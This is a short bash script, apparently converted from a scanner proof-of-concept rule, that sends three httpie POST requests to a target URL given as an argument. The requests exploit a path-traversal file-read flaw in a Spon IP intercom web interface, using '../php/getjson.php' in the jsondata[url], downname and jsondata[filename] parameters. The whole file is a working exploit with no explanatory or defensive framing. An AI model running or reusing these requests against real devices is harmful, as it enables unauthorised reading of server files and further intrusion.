#!/bin/bash
# Converted from pocs\spon-ip-intercom-file-read.yml


echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/php/rj_get_token.php" "Content-Type:application/x-www-form-urlencoded; charset=UTF-8" "jsondata[url]=../php/getjson.php
"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe POST "$1/php/exportrecord.php?downname=../php/getjson.php" "Content-Type:application/x-www-form-urlencoded; charset=UTF-8"

echo "Using ./bin/httpie.exe to run rule r3..."
./bin/httpie.exe POST "$1/php/getjson.php" "Content-Type:application/x-www-form-urlencoded; charset=UTF-8" "jsondata[filename]=../php/getjson.php
"
